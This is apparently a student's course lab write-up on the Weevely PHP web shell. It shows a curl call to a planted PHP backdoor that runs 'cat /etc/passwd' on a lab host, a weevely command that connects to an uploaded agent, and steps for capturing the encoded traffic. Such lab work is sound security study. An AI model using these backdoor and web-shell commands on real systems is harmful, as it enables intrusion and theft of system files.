# Lab 8.1 - Weevely

## Provide a screenshot that shows the relevant tcp stream similar to the one below.  Create a capture filter on port 80 when you do so

Use the same backdoor we set up during week 7
```
curl http://10.0.5.25/upload/Deane_BD.php?cmd=cat+/etc/passwd
```

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/ed59d619-e712-4132-83c9-b99621af3991)

## Investigate weevely (a tool in kali). Create a php agent that is uniquely named, upload the agent to pippin and carry on a session similar to the one shown in the screenshot.  Provide a screenshot of your session.

Use the same method to upload the php agent as the backdoor in week 7

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/aa33d450-fb52-46a9-a86c-14550cf8bc43)

```
weevely http://10.0.5.25/upload/deane_weevly.php passwd1234
```

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/c7c6bb6d-a88e-4a6b-9103-34bed5267167)

## Provide a screenshot similar to the one below that displays the encoded tcp stream from a weevely dump of /etc/passwd. Make sure to use a capture filter of port 80, to limit traffic.

Using the capture filter for `tcp port 80` and then filter by `tcp.stream eq 1` and run `cat /etc/passwd` on weevely agent


![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/c323e149-840a-4ac0-9c82-a4231f8511f5)

